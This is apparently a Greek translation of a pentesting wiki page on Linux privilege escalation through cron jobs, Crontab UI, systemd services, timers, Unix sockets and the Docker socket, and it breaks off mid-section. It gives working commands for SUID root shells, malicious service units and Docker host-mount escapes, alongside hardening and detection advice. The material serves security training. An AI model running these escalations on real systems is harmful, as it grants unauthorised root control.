Αν ένας διαδικτυακός πίνακας «Διεπαφή χρήστη Crontab» (alseambusher/crontab-ui) εκτελείται ως root και είναι δεσμευμένος μόνο στη διεύθυνση loopback, μπορείτε και πάλι να αποκτήσετε πρόσβαση μέσω προώθησης τοπικής θύρας SSH και να δημιουργήσετε μια προνομιούχα εργασία για κλιμάκωση προνομίων.<sup>[[1]](#references)[[4]](#references)</sup>

Τυπική αλυσίδα
- Εντοπίστε θύρα που ακούει μόνο στο loopback (π.χ. 127.0.0.1:8000) και το Basic-Auth realm μέσω των `ss -ntlp` / `curl -v localhost:8000`
- Βρείτε διαπιστευτήρια σε λειτουργικά τεχνουργήματα:
  - Αντίγραφα ασφαλείας/σενάρια με `zip -P <password>`
  - μονάδα systemd που εκθέτει τα `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Δημιουργήστε σήραγγα και συνδεθείτε:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Δημιουργήστε μια εργασία με αυξημένα προνόμια και εκτελέστε την αμέσως (δημιουργεί κέλυφος SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Χρησιμοποιήστε το:
```bash
/tmp/rootshell -p   # root shell
```

Ενίσχυση ασφάλειας
- Μην εκτελείτε το Crontab UI ως root· περιορίστε το με ειδικό χρήστη και ελάχιστα δικαιώματα
- Δεσμεύστε το στο localhost και περιορίστε επιπλέον την πρόσβαση μέσω τείχους προστασίας/VPN· μην επαναχρησιμοποιείτε κωδικούς πρόσβασης
- Αποφύγετε την ενσωμάτωση μυστικών σε αρχεία μονάδων· χρησιμοποιήστε αποθήκες μυστικών ή EnvironmentFile προσβάσιμο μόνο από τον root
- Ενεργοποιήστε τον έλεγχο και την καταγραφή για εκτελέσεις εργασιών κατ’ απαίτηση

Ελέγξτε αν κάποια προγραμματισμένη εργασία είναι ευάλωτη. Ίσως μπορείτε να εκμεταλλευτείτε ένα σενάριο που εκτελείται από τον root (ευπάθεια με χαρακτήρες wildcard; μπορείτε να τροποποιήσετε αρχεία που χρησιμοποιεί ο root; να χρησιμοποιήσετε συμβολικούς συνδέσμους; να δημιουργήσετε συγκεκριμένα αρχεία στον κατάλογο που χρησιμοποιεί ο root;).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Αν χρησιμοποιείται το `run-parts`, ελέγξτε ποια ονόματα θα εκτελεστούν πραγματικά:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Έτσι αποφεύγονται τα ψευδώς θετικά. Ένας εγγράψιμος περιοδικός κατάλογος είναι χρήσιμος μόνο αν το όνομα αρχείου του φορτίου σας ταιριάζει με τους τοπικούς κανόνες του `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Διαδρομή Cron

Για παράδειγμα, μέσα στο _/etc/crontab_ μπορείτε να βρείτε το PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Παρατηρήστε ότι ο χρήστης «user» έχει δικαιώματα εγγραφής στο /home/user_)

Αν μέσα σε αυτό το crontab ο χρήστης root επιχειρήσει να εκτελέσει κάποια εντολή ή κάποιο σκριπτ χωρίς να ορίσει τη διαδρομή. Για παράδειγμα: _\* \* \* \* root overwrite.sh_\
Τότε μπορείτε να αποκτήσετε ένα κέλυφος root χρησιμοποιώντας:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron με χρήση σκριπτ που περιέχει χαρακτήρα wildcard (εισαγωγή μέσω wildcard)

Αν ένα script που εκτελείται από τον root περιέχει ένα «\*» μέσα σε μια εντολή, θα μπορούσατε να το εκμεταλλευτείτε για να προκαλέσετε απρόσμενα πράγματα (όπως κλιμάκωση προνομίων). Παράδειγμα:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Αν πριν από τον χαρακτήρα μπαλαντέρ υπάρχει μια διαδρομή όπως** _**/some/path/\***_ **, δεν είναι ευάλωτο (ούτε καν το** _./\*_ **δεν είναι).**

Διαβάστε την ακόλουθη σελίδα για περισσότερα κόλπα εκμετάλλευσης wildcard:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Εισαγωγή μέσω αριθμητικής επέκτασης του Bash σε αναλυτές αρχείων καταγραφής cron

Η αριθμητική του Bash μπορεί να ερμηνεύσει μη έμπιστο κείμενο ως έκφραση. Σε επηρεαζόμενα περιβάλλοντα Bash, ένας δείκτης πίνακα μέσα σε αυτήν την έκφραση μπορεί να αξιολογήσει μια υποκατάσταση εντολής. Αν ένας προνομιούχος cron/αναλυτής τοποθετήσει κείμενο αρχείου καταγραφής που ελέγχεται από επιτιθέμενο σε μια τέτοια αριθμητική σύγκριση, η υποκατάσταση μπορεί να εκτελεστεί με την ταυτότητα του αναλυτή.<sup>[[22]](#references)</sup> Αυτό εξαρτάται από την ακριβή έκφραση Bash και την έκδοση· μια απλή συμβολοσειρά `$(...)0` σε μια επεκταμένη μεταβλητή δεν αποτελεί από μόνη της αξιόπιστη απόδειξη επαναξιολόγησης.

Η είσοδος μπορεί επίσης να προέρχεται από μεταδεδομένα αρχείου ή από άλλο πεδίο που διαβάζεται από θέση εγγράψιμη από τον χρήστη. Για παράδειγμα, ένα προνομιούχο σκριπτ εκκαθάρισης που διαβάζει την ετικέτα `Producer` μιας εικόνας και τη συγκρίνει με το `[[ "$producer" -eq "expected" ]]` εκτελεί αριθμητική σύγκριση, παρόλο που η μεταβλητή βρίσκεται μέσα σε εισαγωγικά. Εντοπίστε την ταυτότητα με την οποία εκτελείται η προγραμματισμένη εργασία, ποια αρχεία μπορούν να παρέχουν την ετικέτα, τυχόν μετασχηματισμούς πριν από τη σύγκριση και την ακριβή συμπεριφορά του Bash. Για ετικέτες κειμένου, χρησιμοποιήστε σύγκριση συμβολοσειρών· για αριθμούς, επικυρώστε ότι η είσοδος αποτελείται από δεκαδικά ψηφία πριν από την αριθμητική πράξη. Δείτε τους [κανόνες αριθμητικής του Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Τυπικό ευάλωτο μοτίβο:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Ασφαλής τοπικός έλεγχος συμπεριφοράς για τον μηχανισμό δείκτη πίνακα (χωρίς προνομιούχα διεργασία ή αλλαγή αρχείων):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Εντοπίστε το πραγματικό προγραμματισμένο σκριπτ και την κυριολεκτική διαδρομή εισόδου που ανοίγει. Ακόμη κι όταν το ίδιο το αρχείο καταγραφής δεν είναι εγγράψιμο, ένας χρήστης που μπορεί να γράψει στον μη sticky γονικό κατάλογό του και να τον διασχίσει ενδέχεται να μπορεί να αντικαταστήσει την καταχώριση καταλόγου του· το `namei -l` βοηθά να διακριθούν αυτά τα δικαιώματα. Μια διαφορετική εγγράψιμη διαδρομή αρχείου καταγραφής, ένας μη αναγνώσιμος χρονοπρογραμματιστής ή ένας αναλυτής που δεν αξιολογεί ποτέ αυτό το πεδίο ως αριθμητική Bash δεν τεκμηριώνει αυτήν τη διαδρομή.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Αντικατάσταση σκριπτ cron και συμβολικός σύνδεσμος

Αν **μπορείτε να τροποποιήσετε ένα σκριπτ cron** που εκτελείται από τον root, μπορείτε πολύ εύκολα να αποκτήσετε ένα κέλυφος:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Αν το σκριπτ που εκτελείται από τον root χρησιμοποιεί έναν **κατάλογο στον οποίο έχετε πλήρη πρόσβαση**, ίσως είναι χρήσιμο να διαγράψετε αυτόν τον φάκελο και να **δημιουργήσετε έναν συμβολικό σύνδεσμο προς έναν άλλο φάκελο** που περιέχει ένα σκριπτ υπό τον έλεγχό σας

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Επικύρωση συμβολικών συνδέσμων και ασφαλέστερος χειρισμός αρχείων

Κατά την εξέταση προνομιούχων σκριπτ/δυαδικών αρχείων που διαβάζουν ή γράφουν αρχεία μέσω διαδρομής, επαληθεύστε τον τρόπο χειρισμού των συνδέσμων:

- Η `stat()` ακολουθεί έναν συμβολικό σύνδεσμο και επιστρέφει τα μεταδεδομένα του στόχου.
- Η `lstat()` επιστρέφει τα μεταδεδομένα του ίδιου του συνδέσμου.
- Οι `readlink -f` και `namei -l` βοηθούν στην επίλυση του τελικού στόχου και εμφανίζουν τα δικαιώματα κάθε συστατικού της διαδρομής.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Για τους υπεύθυνους άμυνας/προγραμματιστές, ασφαλέστερες πρακτικές προστασίας από τεχνάσματα με συμβολικούς συνδέσμους περιλαμβάνουν:

- Το `O_EXCL` με `O_CREAT`: αποτυγχάνει αν η διαδρομή υπάρχει ήδη (αποκλείει συνδέσμους/αρχεία που έχει δημιουργήσει εκ των προτέρων ο εισβολέας).
- Το `openat()`: λειτουργεί σχετικά με έναν έμπιστο περιγραφέα αρχείου καταλόγου.
- Το `mkstemp()`: δημιουργεί προσωρινά αρχεία ατομικά, με ασφαλή δικαιώματα.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Δυαδικά cron με προσαρμοσμένη υπογραφή και εγγράψιμα payload
Ένας απλός χρήστης που μπορεί να γράψει στο ακριβές δυαδικό αρχείο το οποίο εκτελείται από μια εργασία cron του root μπορεί να υπερβεί ένα όριο προνομίων, όμως ένας έλεγχος προσαρμοσμένης υπογραφής μπορεί να απορρίψει ένα μη υπογεγραμμένο υποκατάστατο. Στην τεκμηριωμένη περίπτωση, το ELF που ανήκε στον root είχε λειτουργία `0760`, επιτρέποντας σε μέλος της ομάδας του να το τροποποιεί, ενώ ο κάτοχος root μπορούσε να το εκτελεί. Ένα ορατό ίχνος διεργασιών έδειξε το `objcopy` να εξάγει το `.text_sig` πριν η εργασία εκτελέσει το δυαδικό αρχείο· το πλήρες σκριπτ επαλήθευσης δεν ήταν αναγνώσιμο.<sup>[[2]](#references)</sup>

Το υποκατάστατο που πέτυχε υπογράφηκε με υλικό ιδιωτικής υπογραφής που είχε διαρρεύσει, χρησιμοποιώντας έναν υπογράφοντα ELF. Η [τεκμηρίωση μορφής](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) του περιγράφει ένα τμήμα υπογραφής που προκύπτει από το `.text` του εκτελέσιμου αρχείου. Δεν αποδεικνύεται ότι η απλή προσθήκη ενός πιστοποιητικού ή μιας συμβολοσειράς που ταιριάζει στο `.text_sig` ικανοποιεί τον μη ορατό επαληθευτή. Πριν καταλήξετε ότι ένα εγγράψιμο υπογεγραμμένο δυαδικό αρχείο είναι ευάλωτο, ελέγξτε την πραγματική προγραμματισμένη διαδρομή, την πραγματική πρόσβαση εγγραφής, την εκτέλεση από τον root και την πολιτική επαλήθευσης. Ένα τμήμα `.text_sig` από μόνο του αποτελεί απλώς ένδειξη για περαιτέρω εξέταση.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Συχνές εργασίες cron

Μπορείτε να παρακολουθείτε τις διεργασίες για να εντοπίσετε όσες εκτελούνται κάθε 1, 2 ή 5 λεπτά. Ίσως μπορέσετε να το εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας.

Για παράδειγμα, για να **παρακολουθείτε ανά 0,1 δευτερόλεπτα για 1 λεπτό**, να **ταξινομείτε με βάση τις εντολές που εκτελέστηκαν λιγότερες φορές** και να διαγράφετε τις εντολές που εκτελέστηκαν τις περισσότερες φορές, μπορείτε να κάνετε το εξής:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Μπορείτε επίσης να χρησιμοποιήσετε το** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (θα παρακολουθεί και θα εμφανίζει κάθε διεργασία που ξεκινά).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Αντίγραφα ασφαλείας root που διατηρούν τα bit λειτουργίας που έχει ορίσει ο εισβολέας (pg_basebackup)

Αν μια εργασία cron που εκτελείται ως root καλεί το `pg_basebackup` (ή οποιαδήποτε αναδρομική αντιγραφή) σε έναν κατάλογο βάσης δεδομένων στον οποίο έχεις δικαίωμα εγγραφής, μπορείς να τοποθετήσεις ένα **δυαδικό αρχείο SUID/SGID** , το οποίο θα αντιγραφεί ξανά ως **root:root** με τα ίδια bit λειτουργίας στην έξοδο του αντιγράφου ασφαλείας.<sup>[[26]](#references)</sup>

Τυπική διαδικασία εντοπισμού (ως χρήστης βάσης δεδομένων με χαμηλά προνόμια):
- Χρησιμοποίησε το `pspy` για να εντοπίσεις μια εργασία cron του root που καλεί κάτι σαν το `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` κάθε λεπτό.
- Επιβεβαίωσε ότι έχεις δικαίωμα εγγραφής στο πηγαίο σύμπλεγμα (π.χ. `/var/lib/postgresql/14/main`) και ότι ο προορισμός (`/opt/backups/current`) ανήκει στον root μετά την εκτέλεση της εργασίας.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Αυτό λειτουργεί επειδή το `pg_basebackup` διατηρεί τα bit λειτουργίας των αρχείων κατά την αντιγραφή του συμπλέγματος· όταν εκτελείται από τον root, τα αρχεία προορισμού αποκτούν **ιδιοκτησία root και SUID/SGID που έχει επιλέξει ο εισβολέας**. Κάθε παρόμοια προνομιούχα διαδικασία δημιουργίας αντιγράφων ασφαλείας/αντιγραφής που διατηρεί τα δικαιώματα και γράφει σε εκτελέσιμη θέση είναι ευάλωτη.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Αόρατες εργασίες cron

Είναι δυνατό να δημιουργηθεί μια εργασία cron **βάζοντας έναν χαρακτήρα carriage return μετά από ένα σχόλιο** (χωρίς χαρακτήρα νέας γραμμής), και η εργασία cron θα λειτουργήσει. Παράδειγμα (προσέξτε τον χαρακτήρα carriage return):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Για να εντοπίσεις αυτού του είδους τις κρυφές εγγραφές, εξέτασε τα αρχεία cron με εργαλεία που εμφανίζουν τους χαρακτήρες ελέγχου:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Υπηρεσίες

### <span class="translation-source-anchor" id="writable-service-files"></span>Εγγράψιμα αρχεία _.service_

Έλεγξε αν μπορείς να γράψεις σε κάποιο αρχείο `.service`· αν μπορείς, **θα μπορούσες να το τροποποιήσεις** ώστε να **εκτελεί** την **κερκόπορτά** σου όταν η υπηρεσία **εκκινείται**, **επανεκκινείται** ή **διακόπτεται** (ίσως χρειαστεί να περιμένεις μέχρι να γίνει επανεκκίνηση του μηχανήματος).\
Για παράδειγμα, δημιούργησε την κερκόπορτά σου μέσα στο αρχείο .service με το **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Εγγράψιμα εκτελέσιμα αρχεία υπηρεσιών

Έχε υπόψη ότι αν έχεις **δικαιώματα εγγραφής σε εκτελέσιμα αρχεία που χρησιμοποιούνται από υπηρεσίες**, μπορείς να τα αντικαταστήσεις με κερκόπορτες, ώστε αυτές να εκτελούνται όταν επανεκκινούν οι υπηρεσίες.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH του systemd – Σχετικές διαδρομές

Μπορείς να δεις το PATH που χρησιμοποιεί το **systemd** με:

```bash
systemctl show-environment
```

Αν διαπιστώσεις ότι μπορείς να **γράψεις** σε οποιονδήποτε από τους φακέλους της διαδρομής, ίσως μπορέσεις να **κλιμακώσεις τα προνόμιά σου**. Αναζήτησε **σχετικές διαδρομές που χρησιμοποιούνται σε αρχεία διαμόρφωσης υπηρεσιών** , όπως:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Στη συνέχεια, δημιούργησε ένα **εκτελέσιμο αρχείο** με **το ίδιο όνομα με το δυαδικό αρχείο της σχετικής διαδρομής** μέσα σε φάκελο του PATH του systemd στον οποίο έχεις δικαίωμα εγγραφής. Όταν ζητηθεί από την υπηρεσία να εκτελέσει την ευάλωτη ενέργεια (**Έναρξη**, **Διακοπή**, **Επαναφόρτωση**), θα **εκτελεστεί η κερκόπορτά** σου (οι χρήστες χωρίς προνόμια συνήθως δεν μπορούν να ξεκινούν/διακόπτουν υπηρεσίες, αλλά έλεγξε αν μπορείς να χρησιμοποιήσεις το `sudo -l`).

**Μάθε περισσότερα για τις υπηρεσίες με την εντολή `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Χρονομετρητές**

Οι **χρονομετρητές** είναι αρχεία μονάδων του systemd, των οποίων το όνομα τελειώνει σε `**.timer**` και τα οποία ελέγχουν αρχεία `**.service**` ή συμβάντα. Οι **χρονομετρητές** μπορούν να χρησιμοποιηθούν ως εναλλακτική λύση στο cron, καθώς υποστηρίζουν ενσωματωμένα συμβάντα ημερολογιακού και μονοτονικού χρόνου και μπορούν να εκτελούνται ασύγχρονα.

Μπορείτε να απαριθμήσετε όλους τους χρονοδιακόπτες με:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Εγγράψιμοι χρονοδιακόπτες

Αν μπορείτε να τροποποιήσετε έναν χρονοδιακόπτη, μπορείτε να τον κάνετε να εκτελέσει ορισμένες μονάδες του systemd.unit (όπως ένα `.service` ή ένα `.target`)

```bash
Unit=backdoor.service
```

Στην τεκμηρίωση μπορείτε να διαβάσετε τι είναι η μονάδα:

> Η μονάδα που ενεργοποιείται όταν λήξει αυτός ο χρονοδιακόπτης. Το όρισμα είναι ένα όνομα μονάδας, με κατάληξη διαφορετική από ".timer". Αν δεν καθοριστεί, αυτή η τιμή προεπιλέγεται σε μια υπηρεσία που έχει το ίδιο όνομα με τη μονάδα χρονοδιακόπτη, εκτός από την κατάληξη. (Βλ. παραπάνω.) Συνιστάται το όνομα της μονάδας που ενεργοποιείται και το όνομα της μονάδας χρονοδιακόπτη να είναι πανομοιότυπα, εκτός από την κατάληξη.

Επομένως, για να καταχραστείτε αυτήν την άδεια θα πρέπει να:

- Βρείτε κάποια μονάδα systemd (όπως μια `.service`) που **εκτελεί ένα εγγράψιμο δυαδικό αρχείο**
- Βρείτε κάποια μονάδα systemd που **εκτελεί μια σχετική διαδρομή** και έχετε **δικαιώματα εγγραφής** στο **PATH του systemd** (ώστε να προσποιηθείτε ότι είστε αυτό το εκτελέσιμο αρχείο)

**Μάθετε περισσότερα για τους χρονοδιακόπτες με την εντολή `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Ενεργοποίηση χρονοδιακόπτη**

Για να ενεργοποιήσετε έναν χρονοδιακόπτη χρειάζεστε δικαιώματα root και πρέπει να εκτελέσετε:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Σημειώστε ότι ο **χρονοδιακόπτης** **ενεργοποιείται** δημιουργώντας έναν συμβολικό σύνδεσμο προς αυτόν στο `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Υποδοχές

Οι υποδοχές τομέα Unix (UDS) επιτρέπουν την **επικοινωνία διεργασιών** στον ίδιο ή σε διαφορετικούς υπολογιστές, στο πλαίσιο μοντέλων πελάτη-διακομιστή. Χρησιμοποιούν τυπικά αρχεία περιγραφέων Unix για την επικοινωνία μεταξύ υπολογιστών και ρυθμίζονται μέσω αρχείων `.socket`.<sup>[[14]](#references)</sup>

Οι υποδοχές μπορούν να ρυθμιστούν με αρχεία `.socket`.

**Μάθετε περισσότερα για τις υποδοχές με την εντολή `man systemd.socket`.** Μέσα σε αυτό το αρχείο μπορούν να ρυθμιστούν αρκετές ενδιαφέρουσες παράμετροι:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Αυτές οι επιλογές διαφέρουν μεταξύ τους, αλλά συνοπτικά χρησιμοποιούνται για να **υποδείξουν πού θα ακούει** η υποδοχή (τη διαδρομή του αρχείου υποδοχής AF_UNIX, τη διεύθυνση IPv4/6 ή/και τον αριθμό θύρας στην οποία θα ακούει κ.λπ.)
- `Accept`: Δέχεται μια δυαδική τιμή. Αν είναι **true**, **δημιουργείται μια παρουσία υπηρεσίας για κάθε εισερχόμενη σύνδεση** και σε αυτήν μεταβιβάζεται μόνο η υποδοχή σύνδεσης. Αν είναι **false**, όλες οι υποδοχές ακρόασης οι ίδιες **μεταβιβάζονται στη μονάδα υπηρεσίας που εκκινείται** και δημιουργείται μόνο μία μονάδα υπηρεσίας για όλες τις συνδέσεις. Αυτή η τιμή αγνοείται για υποδοχές datagram και FIFO, όπου μία μονάδα υπηρεσίας χειρίζεται πάντα όλη την εισερχόμενη κίνηση. **Η προεπιλογή είναι false**. Για λόγους απόδοσης, συνιστάται οι νέοι δαίμονες να γράφονται μόνο με τρόπο κατάλληλο για `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Δέχεται μία ή περισσότερες γραμμές εντολών, οι οποίες **εκτελούνται πριν** ή **μετά** από τη **δημιουργία** και τη σύνδεση των **υποδοχών**/FIFO ακρόασης, αντίστοιχα. Το πρώτο στοιχείο της γραμμής εντολών πρέπει να είναι ένα απόλυτο όνομα αρχείου, ακολουθούμενο από ορίσματα για τη διεργασία.
- `ExecStopPre`, `ExecStopPost`: Πρόσθετες **εντολές** που **εκτελούνται πριν κλείσουν** ή **αφού κλείσουν** τα οι **υποδοχές**/FIFOs ακρόασης **κλείνουν** και αφαιρούνται, αντίστοιχα.
- `Service`: Καθορίζει το όνομα της μονάδας **υπηρεσίας** **που θα ενεργοποιηθεί** σε περίπτωση **εισερχόμενης κίνησης**. Αυτή η ρύθμιση επιτρέπεται μόνο για sockets με Accept=no. Από προεπιλογή, χρησιμοποιείται η υπηρεσία που έχει το ίδιο όνομα με το socket (με αντικατάσταση του επιθέματος). Στις περισσότερες περιπτώσεις, δεν θα πρέπει να χρειάζεται να χρησιμοποιήσετε αυτήν την επιλογή.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Εγγράψιμα αρχεία .socket

Αν εντοπίσετε ένα **εγγράψιμο** αρχείο `.socket`, μπορείτε να **προσθέσετε** στην αρχή της ενότητας `[Socket]` κάτι όπως: `ExecStartPre=/home/kali/sys/backdoor`, ώστε η κερκόπορτα να εκτελεστεί πριν δημιουργηθεί το socket. Επομένως, **πιθανότατα θα χρειαστεί να περιμένετε μέχρι να γίνει επανεκκίνηση του μηχανήματος.**\
_Σημειώστε ότι το σύστημα πρέπει να χρησιμοποιεί τη διαμόρφωση αυτού του αρχείου socket, διαφορετικά η κερκόπορτα δεν θα εκτελεστεί_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Ενεργοποίηση μέσω socket + εγγράψιμη διαδρομή μονάδων (δημιουργία υπηρεσίας που λείπει)

Μια άλλη εσφαλμένη διαμόρφωση με σοβαρές επιπτώσεις είναι η εξής:

- Μια μονάδα socket με `Accept=no` και `Service=<name>.service`
- η μονάδα υπηρεσίας στην οποία γίνεται αναφορά απουσιάζει
- ένας εισβολέας μπορεί να γράψει στο `/etc/systemd/system` (ή σε κάποια άλλη διαδρομή αναζήτησης μονάδων)

Σε αυτήν την περίπτωση, ο εισβολέας μπορεί να δημιουργήσει `<name>.service`, έπειτα να προκαλέσει κίνηση προς το socket, ώστε το systemd να φορτώσει και να εκτελέσει τη νέα υπηρεσία ως root.

Γρήγορη ροή:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Εγγράψιμα sockets

Αν **εντοπίσετε κάποιο εγγράψιμο socket** (_εδώ μιλάμε για Unix Sockets και όχι για τα αρχεία διαμόρφωσης `.socket`_), τότε **μπορείτε να επικοινωνήσετε** με αυτό το socket και ίσως να εκμεταλλευτείτε κάποια ευπάθεια.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Απαρίθμηση Unix Sockets

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Ακατέργαστη σύνδεση

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Παράδειγμα εκμετάλλευσης:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Υποδοχές HTTP

Σημειώστε ότι μπορεί να υπάρχουν ορισμένα **sockets που ακούνε αιτήματα HTTP** (_δεν αναφέρομαι σε αρχεία .socket, αλλά σε αρχεία που λειτουργούν ως unix sockets_). Μπορείτε να το ελέγξετε με:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Αν το socket **απαντήσει σε αίτημα HTTP** , τότε μπορείτε να **επικοινωνήσετε** μαζί του και ίσως να **εκμεταλλευτείτε κάποια ευπάθεια**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Εγγράψιμο Docker Socket

Το socket του Docker, που βρίσκεται συχνά στη διαδρομή `/var/run/docker.sock`, είναι ένα κρίσιμο αρχείο που πρέπει να προστατεύεται. Από προεπιλογή, είναι εγγράψιμο από τον χρήστη `root` και τα μέλη της ομάδας `docker`. Η δυνατότητα εγγραφής σε αυτό το socket μπορεί να οδηγήσει σε κλιμάκωση προνομίων. Ακολουθεί μια ανάλυση του τρόπου με τον οποίο μπορεί να γίνει αυτό, καθώς και εναλλακτικές μέθοδοι αν δεν είναι διαθέσιμο το Docker CLI.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Κλιμάκωση προνομίων με το Docker CLI**

Αν έχετε δικαίωμα εγγραφής στο Docker socket, μπορείτε να κλιμακώσετε τα προνόμιά σας χρησιμοποιώντας τις ακόλουθες εντολές:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Αυτές οι εντολές σάς επιτρέπουν να εκτελέσετε ένα κοντέινερ με πρόσβαση επιπέδου root στο σύστημα αρχείων του κεντρικού υπολογιστή.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Άμεση χρήση του Docker API**

Σε περιπτώσεις όπου το Docker CLI δεν είναι διαθέσιμο, εξακολουθεί να είναι δυνατή η κατάχρηση του Docker socket μέσω ακατέργαστων αιτημάτων HTTP μέσω του Unix socket. Η πιο αξιόπιστη ροή είναι η εξής:

- δημιουργία ενός βοηθητικού κοντέινερ μακράς διάρκειας, με προσαρτημένο τον ριζικό κατάλογο του κεντρικού υπολογιστή μέσω bind mount
- εκκίνηση του
- δημιουργία μιας παρουσίας `exec` μέσα σε αυτό το βοηθητικό κοντέινερ
- εκκίνηση της παρουσίας `exec` και ανάγνωση της εξόδου μέσω του API

**Καταχώριση εικόνων Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Δημιουργία και εκκίνηση βοηθητικού κοντέινερ**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Δημιουργία μιας παρουσίας exec**

